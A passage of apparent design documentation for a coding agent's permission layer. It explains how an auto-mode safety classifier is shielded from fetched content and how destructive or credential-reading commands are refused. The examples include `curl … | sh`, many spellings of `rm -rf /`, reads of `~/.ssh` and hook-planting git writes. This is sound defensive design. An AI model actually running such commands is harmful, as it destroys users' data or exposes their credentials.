An edit or a write whose added lines hold a credential shape is put to the
person in every mode that would have run it unasked: accept-edits, auto, and a
session grant of edits all answer before the card, and none of them answers
this one. The card says so first — a warning row beside the level, `⚠ adds 1
anthropic key · line 12`, naming the kind and the line and never the value —
and offers no grant, as a flagged card offers none. The lines are read with
the scrub's own table of shapes, and only the lines the change adds count: a
key the file already held is not the edit's to answer for
([`secrets.md`](secrets.md#the-shapes-it-knows-without-being-told)). A
sub-agent's write is asked the same way: its routed card carries the same row,
and the child's own mode does not answer it
([`subagents.md`](subagents.md#a-child-answers-to-the-session)).
The classifier is not consulted about one: where the policy asks, the answer
stays an ask, and a classifier that would have allowed it is never run.

Why it asks and does not refuse: the person may mean it — a fixture, a
template with a placeholder that happens to match. But a key written to disk
is a key in the next commit, the next backup and the next paste, and the
cheapest place to stop it is the first door, before the file exists, rather
than the last, where the commit refuses it
([`secrets.md`](secrets.md#a-secret-does-not-get-committed)). It is the
fail-closed stance of [the classifier](#the-classifier-fails-closed) applied
to a different doubt: where the product cannot tell an intended write from a
leak, the answer is a person, never a yes.

Plan and read-only mode still refuse the write outright, and the deny lists
still answer first. A no is the ordinary denial; the model is told nothing
new, and reads it as it reads any declined edit.

## The classifier is shown what the session did, never what it read

The evidence a verdict is reached on is the recent conversation, the proposed
call, and a line for each of the session's recent tool calls: the tool's name,
the one argument worth showing, and whether it worked.

The rows are there because one of the rules cannot be answered without them.
The classifier is asked to deny an action that runs instructions obtained from
untrusted content, and in a coding session most of what happens between two
sentences is tool calls with no prose at all — so a command proposed straight
after a fetch was being judged on the user's opening request and nothing else.
The rows put the fetch back in front of it.

**What they carry is a name and an outcome word, never output.** A verdict
decides what runs, so a fetched page able to write into the evidence would be
writing its own permission. What a call was pointed at is the agent's own
words and may appear; what came back is somebody else's and does not, however
useful it would be. That is the same boundary the reading a run is steered by
draws, for the same reason
([`coding-agent.md`](coding-agent.md#the-verdict-is-a-steering-signal-so-the-digest-is-a-boundary)).

The rule the classifier is *not* asked to enforce is the boundary a person
states in words — "don't push", "read only". Approving already requires the
action to stay inside the boundaries the user set, and a command a person
wrote down as never is refused by the deny list before any model is paid to
think about it. A rule stated twice is a rule with two places to drift.

## A profile can narrow the classifier, never widen it

A sub-agent started from a profile that says what its commands are for
([`subagents.md`](subagents.md#a-profile-is-a-file)) carries that sentence to
the classifier as evidence of its own, `profile_scope`, on each command the
classifier is asked about for that child — placed after the conversation
that holds the user's request, because it qualifies that request rather than
making one. The instruction says what it may do with it: deny a command
outside it, and never allow one because it covers what the request does not.
A test-runner's profile can therefore turn a `curl` the request might have
stretched to cover into a no; it cannot turn a `git push` nobody asked for
into a yes.

It rides commands and nothing else. It is a statement about commands, and
read against an edit or a fetch it would narrow calls it never described.

Only the person's own profiles send it. Evidence trusted to narrow is still
evidence the classifier weighs, and a checkout's profile is the checkout's
words about the checkout's agent — the party being judged writing part of
the brief it is judged against. So a profile read from anywhere but the
person's own agents directory keeps its sentence off the classifier, and the
spawn card shows it instead, where the person reads it before the child
exists. Which side a file falls on is decided by where it was read from, and
a location neither reading expected falls on the side that sends nothing.

## Blast radius

An approval that names the action but not its consequences pushes the risk
assessment onto the reader, at speed, twenty times a session. They will stop
doing it, and the prompt becomes a keystroke.

So every approval answers three questions before it offers a key:

- **What it touches.** Resolved paths, described from the filesystem — how
  many files, how large, or that it does not exist yet.
- **Whether it can be taken back.** Whether the paths are tracked, partially
  tracked, or not tracked at all, or whether nothing in the workspace changes.
- **Whether the network is open.** What containment actually allows right now
  — not what the command appears to want, and not what was configured.

**Resolution is honest about its limits.** Where the paths a command will
touch cannot be determined, the card says that instead of reporting a
confident nothing. A blast-radius line that quietly under-reports is worse
than no line, because it is trusted.

**A stream is not a directory the work reaches.** Bytes a command writes into
`/dev/null`, `/dev/stdout`, `/dev/stderr`, `/dev/tty` or `/dev/stdin` — a
redirect, `dd of=`, the output of `tee` or `cp` — land in no file, so they are
not outside the working scope and an unattended run is not refused for them,
nor is a card drawn naming `/dev`. Acting on the device file itself is not
that: removing, moving onto, linking over or changing the mode of one still
reaches `/dev`. The list is those five names, exactly, after the path is
cleaned: `/dev/nullx`, `/dev/null/../sda`, any disk and `/dev` itself are
still outside the scope, and the model gets the refusal it always got for
them. The deny mask, the git-store rule and the safety table read the same
line as before.

## Severity moves the default

Where a command is flagged as dangerous, the safe key becomes the default and
running it takes a deliberate second key. The decision is taken once, on the
screen where the command appears, rather than as an afterthought prompt after
it has already been chosen.

A command that reaches execution without having been confirmed somewhere still
gets asked. There is no path that skips both.

**One flagged command is judged rather than always asked: a delete of
scratch.** In auto mode, with a person in front of the session, a recursive
delete, a deleting search or a forced `git clean` goes to the classifier like
any unflagged command, and runs on its yes, where the rules prove all of this
about it:

- every target is resolved — no variable, glob, substitution or relative path
  after a `cd` — and sits below the workspace root, not at it, inside the
  working scope, and reached through no symlink;
- nothing at or under a target is in the repository's index, whether committed
  or only staged, and none of it is a repository of its own — no `.git` at a
  target, inside one, or in a directory between the workspace root and one;
- nothing under a target is a link that leads out of it, and the tree is small
  enough to walk in full (the same bound the card's blast radius walks under);
- nothing else on the line is flagged. A download piped into a shell or run
  in a second step, an interpreter handed what was fetched, a force push, a
  `chmod 777` — any of them beside the delete, and the line keeps its card;
- every other command on the line is an inspection command, one that changes
  nothing. The proof is taken before the line runs, so a move or a link made
  earlier on it (`mv src .tmp/gone && rm -rf .tmp/gone`) would put somewhere
  the proof never looked under the delete. Nor may the line branch or loop,
  or carry the delete behind an escalation.

`rm -rf .tmp/test-build` and an ignored `node_modules` are the cases it is
for: routine clean-ups that raised a card every time and taught the person to
press yes without reading. The row says why no card was drawn: `auto-allowed ·
scratch inside the workspace (untracked)`.

Everything short of that keeps the card it had — a target partly tracked, one
the reading cannot resolve, one outside the scope, a link under the target to
the home directory, a workspace that is not a repository, a git that does not
answer. It is not the classifier that moves the call: the proof decides which
calls the classifier may answer for, and the classifier is asked only what it
is asked about any other command. A classifier's no on one of these is still
a card with its reason, and a classifier that failed is still a card. An
unattended run and a sub-agent are not given the exception; a flagged command
there keeps the answer it always had, unless the run says its machine is
disposable, and then every row that stays on the machine is answered by the
run's flags or its classifier
([`headless.md`](headless.md#a-throwaway-machine-can-be-said-so)).

## One act has many spellings

What counts as dangerous is a small table of verbs and the options they
carry, not a list of strings to look for. `rm -rf`, `rm -r -f`, `rm -fr` and
`rm -R --force` are one command written four ways, and a pattern that knows
the first is a pattern that stops working at the first person who types the
second. So the flag is read out of a bundle and from anywhere in the argument
list, the long spelling counts as the short one, and a command behind `sudo`
is the command it escalates.

The other half of the same failure is a chain. Each command in a line is read
separately, because the dangerous one is rarely the first, and a pattern
anchored to the start of a line sees only the project's `clean` target in
`clean && rm -rf /`, and nothing else. A command is also read where it is being carried rather
than typed: what an interpreter was handed (`sh -c "rm -rf /"`), what a
search was told to run over what it found (`find . -exec rm -rf {} \;`), and
what sits behind an escalation and that escalation's own options. `sudo -E`
and `sudo -u root` are the two spellings that walk past a reader which stops
at the first flag, so what follows an escalation is offered at every word:
shhh cannot tell the value of `-u` from the command behind it without
knowing sudo's option table, and guessing in the safe direction costs one
visible refusal.

A wrapper that changes only how a command runs — `nice`,
`ionice`, `timeout`, `stdbuf`, `setsid`, `exec` — is read the same way, since
its options and `timeout`'s duration are as opaque as sudo's. The shell's own
flow words are read past too: `if x; then rm -rf /; fi`, `while :; do rm -rf
~; done`, `! rm -rf /` and `{ rm -rf /; }` each run an rm, and a reader that
took `then` or `!` for the program saw nothing to flag. A flow word takes no
options, so the word after it is the command, and a parenthesis — a
subshell's, a `case` pattern's — ends one command and begins the next. A
variable is a word like any other: `rm -rf $DIR` is a recursive delete of
whatever it names, not a delete of nothing followed by a program called
`DIR`. The rule [below](#some-targets-are-never-destroyed) reads past the
same wrappers, flow words and parentheses, so a target it can prove is
refused behind any spelling here that the card flags.

Force is not what makes a recursive delete permanent — it only stops `rm`
asking about a write-protected file — so recursion alone is enough to move
the key. The same reading covers the spellings people reach for when they are
in a hurry: a `find` with `-delete`, a `git clean -fdx`, a `git checkout` of
a pathspec rather than a branch, a `chmod 777` with or without `-R`, and an
`mkfs` by any of its names — `mkfs -t ext4` and `mkfs.ext4` format the same
disk.

What stays a pattern in the text is what genuinely is one: a redirection onto
a device, a pipe into an interpreter, a statement in SQL. A table straining
to describe those would say less than the expression it replaced.

## A download run in a second step is the same download

`curl https://example.com/i.sh | sh` is flagged, and the always-ask it moves
the key to is one no mode and no classifier can override. Take the pipe out
and give the file a name — fetch it, then run it on the next command of the
same line — and it is the same untrusted code executed the same way, so it
is read the same way. What makes it that act rather than an ordinary build is
where the file came from: it has to have been written earlier on that line by
something that fetches, as a named output, as a redirection, or as the last
element of the URL, which is where a fetch with no output named puts it.

The anchor is deliberately that narrow. A rule that asked only whether an
interpreter was handed a file something on the line had written would put a
HIGH card in front of every project that builds a bundle and then runs it,
and a warning nobody agrees with is a warning everybody dismisses. An
interpreter pointed at a file that was already there — a task runner, a
server, a checked-in script — says nothing here.

## Some targets are never destroyed

A recursive delete, a search that deletes what it finds, a `git clean`, a
recursive `chmod` or `chown`, a write onto a device and an `mkfs` of one are
read for what they are pointed at, and where that is somewhere no session may
destroy the command is refused by rule: the filesystem root, the home directory, the
workspace root, a repository's git store, a path behind the containment deny
mask, and anywhere outside the working scope. It is answered where the deny
list is — before the mode, before any grant and before the classifier — so
no card is drawn, no earlier batch approval reaches it and no classifier is
paid to think about it. A session, an unattended run, a served session and
every sub-agent refuse it through the same function. A working scope that
holds the filesystem root leaves nothing outside it, and the other five
targets stand, joined by any directory that holds the home directory or the
workspace root; the deny mask is asked of every target, wherever it lies.

It is a rule and not a grade because a grade would have to be believed. A
model's sense of how risky a command is was never calibrated, and it is read
from evidence a fetched page can write into; a block that depends on it can
be talked down. The rule reads the text, the filesystem and the working scope,
which is what the safety table, the blast radius and the scope already read,
and none of those is anything a page can reach. The classifier can only ever
move a call toward a person; this is the one door it never opens.

**The rule refuses only what it can prove.** A target is resolved the way the
card's blast radius is — the paths the text names, stat-ed from the directory
the command runs in, symlinks followed where the command would follow them —
and a target it cannot resolve is not refused: a variable other than the home
directory, a glob, a substitution, a brace expansion, a relative path after a
`cd` earlier in the line, a relative path in a process started somewhere of
its own. Those fall back to the flagged card they always had. `~`, `$HOME` and
`${HOME}` are resolved, because their answer is known, and so is a glob over
every entry of the filesystem root or the home directory (`/*`, `~/*`), which
is that directory. A device is refused whether or not the surface has a
working scope, and the streams every script writes to (`/dev/null`, a
terminal) are not devices here. A symlink removed
without its trailing slash is the link, not what it points at. A search that
deletes only what its tests matched destroys some of a tree rather than the
tree, so it is refused for reaching outside the scope and not for starting at
the workspace root; `git clean` is refused at the workspace root, because what
it deletes there is everything git cannot bring back. `rm -rf .tmp/test-build`
and `rm -rf node_modules` are none of these; they go to the card as before,
or, where they are untracked scratch in auto mode, to the classifier
([above](#severity-moves-the-default)).

**It cannot be lifted**, per session or by configuration. There is no setting
for it and no grant reaches it. A run that says its machine is disposable
puts the whole filesystem in its scope, so nothing is outside it, and the
other targets stand
([`headless.md`](headless.md#a-throwaway-machine-can-be-said-so)). A person who means it types the command
themselves — `!` and `/run` are the person's own and never reach the policy —
and the explanation `/permissions why` gives says so, since that reader is the
one person it is true for.

What the model reads names the target and nothing about a way around it:

> error: this command destroys `<target>`, which is outside what this session
> may destroy. It is refused in every permission mode and no approval can
> allow it, and retrying it under another spelling — another path to the same
> place, a variable, a wrapper — will be refused too. Do the work without
> destroying it, or say what you were trying to do and let the user decide.

## A command that names a protected path is refused

A command line that names a path behind the containment deny mask, or one of
shhh's own files, is refused by rule, for reading it or for writing it: the
check is the one the read tools make before they open a path
([`containment.md`](containment.md#the-readers-honour-the-deny-mask),
[`coding-agent.md`](coding-agent.md#shhhs-own-files-are-not-the-models-to-read)),
put to every word of the line. It is answered where the deny list is — before
the mode, any grant, `--yes`, `--allow`, `--disposable` and the classifier —
in a session, an unattended run, a served session and every sub-agent alike,
a sub-agent's command read from its own directory, and on every
host, contained or not, because the readers make it whatever the containment.
A contained command could not have read the path anyway; refusing it by name
tells the model why, where the kernel would have handed it an empty
directory. The person who means it types the command themselves after `!`.

The path is resolved the way [the destroy rule](#some-targets-are-never-destroyed)
resolves a target: as written, through `~`, `$HOME` and `${HOME}`, and from
the directory the command runs in with every symlink and `..` followed, so a
link in the workspace that leads into `~/.ssh` is the key it leads to. A
protected path named in any position refuses the line, whatever the program
does with it: a copier's source as much as its destination, an archive's
input, `curl -T` and `-d @file`, `dd if=` and `of=`, the database `sqlite3`
opens, `git -C`, and `ssh -i ~/.ssh/key host` too — the person runs that
themselves, or the agent leaves the key out and `ssh` finds its own default,
which names nothing. So does the value after a `=` and after a redirection,
the line inside `sh -c`, `eval` or a command substitution (`$(…)` and
backquotes), and the directory in front of a glob: `cat ~/.ssh/*` names
`~/.ssh`. A name that merely contains a masked directory's (`~/.sshfoo`,
`my.ssh/config`) is not that directory.

**It refuses what the line names, not what a command can reach.** A path the
line builds is not resolved and not refused here: a variable other than the
home directory, glued to a path or standing for one (`~/.ssh/id_rsa${X}`),
`$'…'` quoting, `~+`, a default such as `${HOME:-/}`, another user's home
(`~root`, which is not behind the mask), a relative path read from the
directory a `cd` to a word the line builds went to, or where no directory
is known at all. A relative path is read from every directory the line could
be in when it is not certain which, and refused if any of them refuses it:
`cd ~ && cat .ssh/id_rsa` is followed, since that `cd` ran, in this shell, to a
directory the line names and that exists, but a `cd` that may not have run
(behind `||`, behind a command that can fail before `&&`, in the body of an
`if`, `while` or function, in a brace group), one that ran in a shell of its
own (a subshell, a pipe, a background job), and one whose target the line does
not name (a variable, a substitution, a directory that does not exist, `cd -`,
`popd`) leave the line where it was and add each directory they could have gone
to, the home among them for a word the shell expands. So `true && cd sub; cat
.ssh/id_rsa` and `(cd sub && make); cat .ssh/id_rsa` are read from where the
line began and from `sub`, and a later `cd` resolves from each. A relative path
behind `||`, or later in the same `&&`/`||` list, is also read from every
directory the list has been in, so `false || cat .ssh/id_rsa` is read from
where the list started and `cd sub || cp x p` from there and from `sub`. The
paths are over-read, never under-read: a line whose later path is harmless in
each of those directories is decided as it was, and one that is protected in
only one of them is refused though the shell may never have been there. A
construct opened on one line and a `cd` on the next is the same, and text
whose nesting does not balance is read on the uncertain side. A line that
could be in more than thirty-two directories at once is refused whole, with
a request to name the paths absolutely, since dropping one could drop the one
the shell is in; a relative path in a
process started somewhere of its own, a word no program could open (a name
under a regular file), and one the system will not look up for you, which is
left to the run's own answer. Short options' glued values (`-o/path`),
`file://` paths and brace lists (`~/.{ssh,aws}/x`) are read. After a command
that sets `HOME` to a path (`HOME=/x;`, `export HOME=/x`), a home spelling
is read against both that path and your own, since the setting may be a
subshell's; a `HOME=/x cmd` prefix changes only the command's environment,
so `cmd`'s own `~` is still yours, while the line a `HOME=/x sh -c` carries
is read with `/x` as its home.
Neither is a here-document's body, or the code handed to an interpreter:
`python3 -c 'print(1)'` is as ordinary as it was. A program that opens a
credential it is not told to — the way `curl` and `git` consult `~/.netrc` —
a directory above a protected one, walked by a recursive copy or search or
matched by a glob (`tar c ~`, `ls ~/*`), and a script written by one command
and run by the next are out of its sight too. Those are closed by containment, which masks the paths
from the command itself, and by the secret scrub, which keeps a secret out of
the transcript even when a command does read one. On a host with no
containment mechanism, a run that needs those guarantees should require one
(`--require-sandbox`) rather than rely on reading the command text.

What the model reads is the read tools' own sentence for the path, word for
word, so the command tier teaches nothing the readers do not.

## A command that writes where git runs it is refused

The file tools refuse a write to a path git runs or reads as configuration — a
hook, the repository's config, its `info/` directory, a hooks directory
`core.hooksPath` names, a file an include names
([`containment.md`](containment.md#the-hosts-own-git-runs-nothing-a-command-wrote)).
A command that writes the same path is refused with the same sentence, so the
model is told one thing at both doors. It is answered where the protected-path
rule is — before the mode, any grant, `--yes`, `--allow`, `--disposable` and
the classifier, in a session, an unattended run, a served session and every
sub-agent, a sub-agent's command read from its own directory — because
without a container nothing else stands between a command and a hook that
runs at your next commit.

What is read is what the line writes, not every path it names: a redirection's
target (`>`, `>>`, `>|`, `2>`, glued or not), `dd of=`, and the operands of
`tee`, `touch`, `cp`, `mv`, `ln`, `install`, `rsync` (the destination, or the
directory `-t` names), `chmod`, `chown` and `sed -i` (in any bundle of short
options, or `--in-place`). `cat .git/hooks/pre-commit` and `ls .git/hooks` are
reads and are not refused. The paths come from the same reading the
protected-path rule makes, so `cd`, `sh -c`, `eval`, substitutions and the
home spellings are followed the same way. Behind `sudo`, `env`, `nice`,
`timeout`, `xargs`, `command`, `time` and the like, every word after the
carrier is tried as the verb, because a carrier's own options (`sudo -u root`,
`nice -n 5`) cannot be told from the command behind them.

A `git config` that sets a key writes no path the line names, so the key is
read, and the rule is one sentence: a key that names a program git starts on
its own, or a file it reads as configuration, is refused. The keys are
`core.hooksPath`, `core.fsmonitor`, `core.sshCommand`, `core.askPass`,
`core.gitProxy`, `core.alternateRefsCommand`, `interactive.diffFilter`,
`include.path`, `includeIf.*.path`, an `alias.*` whose value starts with `!`,
`diff.external`, `diff.*.command` and `.textconv`, `filter.*.clean`, `.smudge`
and `.process`, `merge.*.driver`, any `credential.*.helper`, `gpg.*.program`,
`uploadpack.packObjectsHook`, `init.templateDir`, and `remote.*.uploadpack`,
`.receivepack` and `.vcs`, in any scope, `--global` and `--file` included.
Reading a key, listing, and unsetting are not refused. A program a person
starts by naming it — `core.editor`, `core.pager`, `pager.*`,
`sequence.editor`, `mergetool.*.cmd`, `difftool.*.cmd` — is not on the list: a
git the model runs does not open an editor or a merge tool, and these are the
keys a person sets for themselves, so they go to the mode like any command.

**It refuses what the line writes, not what a command can do.** A path the
line builds (`$DIR/pre-commit`), a relative path after a `cd` to a directory
the line builds (read from where the line was, not from there), a config key
built by the shell, code handed to an interpreter
(`python3 -c`), a script one command writes and the next runs, a program that
writes where it is not told to (`git init --template`, `git submodule add`),
a file created by `curl -o` or `tar x`, and a git told a program for one run
with `-c` are not caught. Neither are the person's own global git
configuration reached as a file (`>> ~/.gitconfig`; the file tools' guard does
not name it either, so only the `--global` spelling of a key is refused, and
the mode decides the file), an in-place editor other than `sed` (`perl -pi`),
a read-write open (`1<>`), an option with a value after the destination
(`install evil.sh .git/hooks/pre-commit -m 755`, `cp … --suffix bak`, which
read the value as the destination), and any key not on the list above, which
is closed: `trailer.*.cmd`, `browser.*.cmd` and `sendemail.sendmailcmd` are
examples. A line the reading cannot resolve is answered as it
was before: the mode decides. Containment is what answers those where it is
in force: the store's hooks and config are read-only inside a container. The
person who means it types the command after `!`.

## Denials are two different facts

"You said no" and "a rule said no" are reported differently, and neither is
confusable with "it failed". The reader's next action depends on which one it
was — change your mind, or change your configuration — so collapsing them
destroys the only information they needed. A rule denial says which rule, and
the key on the row asks for the longer answer: the deny list, plan mode, a
path no grant can reach, or one of your own hooks
([`hooks.md`](hooks.md#a-hooks-deny-is-a-rule-denial)) are four different
things to go and change.

A denial is recorded as an act, and carries the mutation rail, because the
point of that rail is finding the moments that mattered.

## A judged denial carries its reason

Most rules only match. The deny list, plan mode, a path no grant can reach —
each answers with the rule's own name, and the name is the whole of what it
had to say. One rule judges instead: auto mode's classifier reads this call,
in this conversation, and writes a sentence about it. That sentence is not the
rule's name and cannot be reported as one.

**Where a person is there, the sentence is on the card.** A judged no is put
to the person rather than refused
([above](#the-classifier-fails-closed)), and what they are answering is the
judgement, so the card states it whole, under the severity, as
`classifier: <reason>` — wrapped rather than cut, because a clipped reason is
the one line on the card the reader cannot check. It goes nowhere else: the
answer they give is theirs, and the row it leaves reads as their allow or
their denial like any other card's.

**Where a no stands as a refusal, it is folded under the row of the call it
refused**, where the reader finds it by opening the refusal they are already
looking at. A refusal is a
moment in a record, and the record is the feed: the row is still there after
the turn has moved on, it is still there ten turns later, and what refused it
is still on it. Anything else asks a reader who scrolled back to a denial to
go somewhere else and hope the answer there is still about this one.

**The prompt frame says nothing about it.** The frame is current state, read
before every keystroke; a judgement about one call three rounds ago is not
state, and a label left there would go on saying something true of a moment
and false of the session. A standing rule the reader wrote *is* state — it
will refuse the next call too, and going and changing it is an act — so a rule
that matched still says so there until the next turn.

`/permissions why` keeps its own answer, and the two are not the same
question. It reports the latest denial, wherever the reader happens to be; the
row reports this one, wherever the denial happens to be.

## A no can say why, and a yes can say what next

A denial reached the model as one fixed sentence: the user declined. Whatever
the reader was thinking when they pressed the key — not that file, not with
that flag, not yet — was lost at the key, and a model that hears only *no*
tries the same act sideways, which the repeat detector then has to catch a
round later. Most denials mean *not like that*, and *like what* is the one
thing the model cannot find out on its own.

So the card's no carries a note, and the sentence the reader writes is what
the model receives in place of the fixed one. The note is the draft: what
the reader was writing when they answered goes with the answer, so saying
why costs no key and no field of its own — a card that lands on a sentence
waits for it, and a reader who wants to say why types it before answering.
An empty draft is the plain answer, and the model cannot tell the two paths
apart. It is
still the reader's denial: the row draws it in the reader's colour and word,
distinct from a rule's, with the note folded under it. A rule that only
matched carries no note there, because it has nothing to say beyond which rule
it was; the one rule that judged folds its own sentence into the same place
([above](#a-judged-denial-carries-its-reason)).

The yes carries one the same way. A note beside an allow is steering: the
act runs, and the sentence joins the conversation before the next round, the
way a message typed while the turn works already does
([`../interface/surfaces.md`](../interface/surfaces.md#the-input-frame)). It
is offered on the card because the card is where the reader has the thought,
and a thought held until the act has finished is usually a thought lost.

## Only the person's own path carries authority

Text from a child, a server or a page is a claim, and only what the person
types — the draft, a steer, a note on a card — is an instruction; so each of
the three reaches the model under a line saying whose words follow, and that
line is part of the code rather than a wording a checkout could replace
([`subagents.md`](subagents.md#what-comes-back-says-what-happened-to-it),
[`mcp.md`](mcp.md#a-server-cannot-vouch-for-itself)).

## An amended command is a new command

A command card offers to run the command as the reader would have written
it. The reader edits the line in place, and what runs is their line. That
line is not the one the model asked about, so nothing decided about the
original carries over: the deny list is read against it, the dangerous shapes
are read against it, its blast radius is resolved again, and the card's three
questions are answered again before it runs. An amendment that would draw a
heavier card draws that card — including one that reaches a directory the card
the reader answered never named, since saying yes to it would put that
directory in the working scope for the rest of the session. Where any of that
refuses the amended line, the refusal is the amended line's — named on the
card, with the line still in the field, since a refusal that threw the line
away would take it at the moment the reader most wants it back — and the
original decision is still waiting.

The model is told what ran in place of what it asked for, in a sentence
ahead of the result rather than as a bare success: a model handed a plain
success reads it as a success of the command it proposed. The transcript row
records the line that ran and says the line was the reader's, because the
transcript is the account of what ran on this machine. An amendment is not a
grant: the next call the model makes is asked about on its own.

## A grant says when it ends

Always-allow grants exactly what the card printed — a command prefix, an
edit's directory, a fetch's host — and it granted it for the session. That is
the right length for a documentation site and the wrong one for a build loop:
twenty test runs in one turn want one answer, and the same answer standing for
the rest of the afternoon is a permission the reader will not remember making.

So a grant has a length, chosen where it is made: this turn, or this session.
A turn-scoped grant expires at the turn's close; a child spawned while it
stands inherits it and loses it when the turn that made it closes, as the
session does. A session grant travels the way it always has. Every grant is
listed with when it ends, counted on the status line while it stands, and can
be revoked before then. The two lengths are the whole set: a grant that
outlives the session is an allowlist entry in the configuration, and is typed
there rather than pressed here.

A grant also has a width, and the reader sees both before choosing. The
pattern the card printed is the ordinary width: a command's leading words, an
edit's directory. Beside it is the narrow one — the line exactly as it stands,
which covers `npm test` and not `npm test --update`; the one file, which
covers it and nothing beside it in its directory — for the reader who will say
yes to this and does not want to have said yes to its family. A fetch has no
narrow width to offer, because a host grant is already exactly the host and
never a suffix of it, so a fetch card offers the two lengths and stops. A
spawn card offers neither a width nor the shorter length, for reasons of its
own ([a read-only role is granted once](#a-read-only-role-is-granted-once)).

A flagged action is offered no grant of any length. "Only for a minute" is
still blanket, and the card says the key is absent rather than dropping it
without a word.

## A file is changed from what was read

The mutating tools used to take their arguments' word for the file underneath
them. Replacing a file carries the whole new content and nothing about the
old, so it overwrote whatever was there — including a file the model had never
looked at, and a file that something else had changed since it did.

Both failures are silent, and both are worst where nobody is watching. A
session shows a diff before it applies anything, so a person can see a rewrite
built on a stale reading. A run with edits auto-approved shows that to nobody,
and a sub-agent working alongside the session is exactly the thing that
changes a file between one round and the next.

So a read records what it showed, and a mutation is checked against it. What
is recorded is a fingerprint of the content rather than a time, because
modification times are a coarse clock on some filesystems and the changes
worth catching are the ones that happened close together.

**The two tools are held to different standards, because they carry different
evidence.** Changing part of a file quotes the text it is replacing, and that
quote has to match exactly and uniquely — a snippet that does came from
somewhere, so an edit is not made to read the file first. Replacing a file
whole quotes nothing, so that one must have read the file, and read all of it:
replacing a file from a partial reading writes over the part that was never
seen.

Staleness applies to both, and to a preview as much as to the act, so a
decision is never put to a person for a change that will be refused after they
approve it.

Being told the file moved is a good outcome, not an obstacle. The instruction
that comes back says what to do — read it again and rebase the change on what
it says now — and one round spent re-reading is the cost of not silently
discarding somebody's work.

**The person is told too, and told which file.** The model gets the
instruction; the person gets a row naming the file and saying it changed since
it was read, with the model's own sentence folded under it. They are the only
party who can say *why* it changed — a second session, an editor, a build —
and a refusal reported as a malformed call takes that question away from them
before they know there was one. A call the model genuinely malformed keeps the
generic line, because the two failures are answered differently: one is
somebody else's work arriving, the other is a round the model will spend
again on its own.

**The same question is asked at the round boundary, not only at the change.**
Asked only at the change, the model spends a round writing something that
cannot land. Asked between rounds, it is told while there is still a round to
re-read in. So every file the model has been shown is re-checked where the
session takes its other readings of the tree, and the ones whose content no
longer matches are named there, in the same block. This is the half the
reading of the tree cannot do for itself: git names the paths that are dirty
and says nothing about what is in them, so a file that was already dirty when
somebody rewrote it in place looks identical either side of the change — and
the file being worked on is nearly always already dirty.

That re-check is cheap by construction. A file whose length changed holds
different content and is never opened; a file whose length and modification
time are both unchanged is taken as untouched; only the remainder is read and
hashed. A rewrite landing in the same second at the same length slips past
that prefilter and is still refused at the change, which hashes
unconditionally.

**The record belongs to a conversation, not to the machine.** One session at
a terminal, or one unattended run, is the only conversation in its process and
has the whole of it. A server holding several sessions over one checkout does
not: a file one session read and a second session then rewrote would be
recorded as freshly shown, so the first session's full overwrite would be
checked against the second session's content, match, and silently discard its
work — which is the one thing the record exists to refuse. So each served
session has a record of its own, and what it may overwrite is decided by what
*it* was shown.

**A conversation that comes back does not come back with its reading.** The
transcript says which files were read; nothing on the machine says what they
held, and they have had however long the conversation was closed to move. So
reopening one records each of those files as read-with-unknown-content: the
first change to one is refused and costs a round, against an edit applied to a
picture nobody can vouch for. A file the transcript never read keeps the
ordinary rule, because a quoted snippet is its own evidence. This is what
reopening means at every door — a session resumed from the command line, a
saved conversation loaded over the one on screen, and a served session that
begins from a conversation somebody else read, a fork's parent included.
Loading empties the record first, because what the conversation being
replaced was shown is no evidence about the one arriving. Starting a new conversation empties it and stops
there: a conversation that has said nothing yet has read nothing.

**A branch switch empties it too, and says so.** Switching rewrites every
tracked file that differs between the two branches, and the reading of the
tree cannot cover that: git compares the tree with its new HEAD, so a file the
switch put back to its committed state is not dirty afterwards and is never
named. So the record is dropped whole at the switch, and the switch's own
result says the working tree changed under every prior read. It is said rather
than left to be found: the refusal on its own arrives a round later, at a
change the model has already composed, and reads as a file nobody opened
rather than as the switch that made it stale. Dropping more than was strictly
necessary costs a re-read; keeping one record too many costs somebody's work.

## A closed verb set is what makes a read a read

Reading a repository's history — who last touched this line, when did this
change, what does this commit look like — used to arrive as a command, because
that is what `git` is. A command is asked about, so in the two careful modes
the reader saw a prompt and in the automatic one the classifier spent a round.
The result is an agent that guesses at history rather than asking, which is
the expensive failure: guessing is free at the moment it happens and wrong
much later.

So the reading half of git is its own tool, with five verbs and nothing else:
status, log, show, diff, blame. It runs like any other read, in every mode,
plan mode included.

The verb set is the whole security argument, and it has to be a set. A tool
that took a subcommand as text would be the command tool with a shorter name.
Because the subcommand can only be one of five, "this cannot commit, check
out, reset, push or clean" is a fact about how the arguments are built rather
than a promise about what the model intends. Everything git does that changes
the repository is still a command, and still asks.

The same reasoning excludes flags, not just subcommands. A read-only tool with
one flag that writes a file is not read-only, and a diff renderer that runs a
program named in someone's configuration is not a reader. Those flags have no
field to arrive in, and refs are restricted to a plain branch, tag or commit
so a value cannot become an option on its way through.

That leaves the reader without the shell's way of keeping a big answer small.
The inspection allowlist refuses any line carrying shell punctuation the
shell would act on, so in
the two read-only modes `git diff --stat … && git diff …` and `git log … |
head` are refused before the analysis starts. The tool's own arguments do the
same work as separate calls: a per-file summary first, then the patch
narrowed to the paths that matter, and a commit count instead of a pipe. That
is why the model is taught the staged read in the tool's own description and
told to prefer the tool over git on a command line in its toolbox line — and
why the read-only and plan paragraphs name no git command, since a paragraph
cannot know whether the session it lands in has the tool or any command at
all. A per-file summary is not a list of which files were added, deleted or
renamed; nothing here pretends it is.

It also reaches past the arguments, because a repository carries configuration
and some of that configuration names a program to run. A repository you
cloned this morning can ask git to run something on every status. The reader
turns those settings off for its own calls, which matters more here than
anywhere else in the tool set: this is the one tool that runs unattended, in
every mode, with nobody asked first.

The SQLite reader takes a language rather than a verb, so its closed set is a
different one: the engine's own. The file is opened in SQLite's read-only
mode with writes switched off for the whole connection, so a statement that
writes is refused by the database, not by shhh's reading of it — a guess
about SQL is not a boundary, and a reader that relied on one would be one
misread keyword from a write. What that mode does not cover is refused before
anything runs, for reasons of its own. Attaching a second database opens
another file by path, around every check the call's own path went through,
and on a read-only connection it would still create the file it names; so
the connection is allowed no second database at all, and the statement is
refused besides. A pragma that sets a value is how the read-only switch
itself would be turned off, so only the pragmas that report are answered,
and only by name. Loading an extension runs a library's code. A statement
holds one statement, since several in one string would run in turn, and a
word that writes anywhere in it refuses it, since a query can end in a
write. The check errs towards refusing — a column named after a keyword has
to be quoted — because the cost of a refusal is a rewritten query and the
cost of the other mistake is not.

## The writing half of git is a tool too

Reading history became a tool because a read that asks is a read the agent
skips. Committing became one for the opposite reason: it is the act that
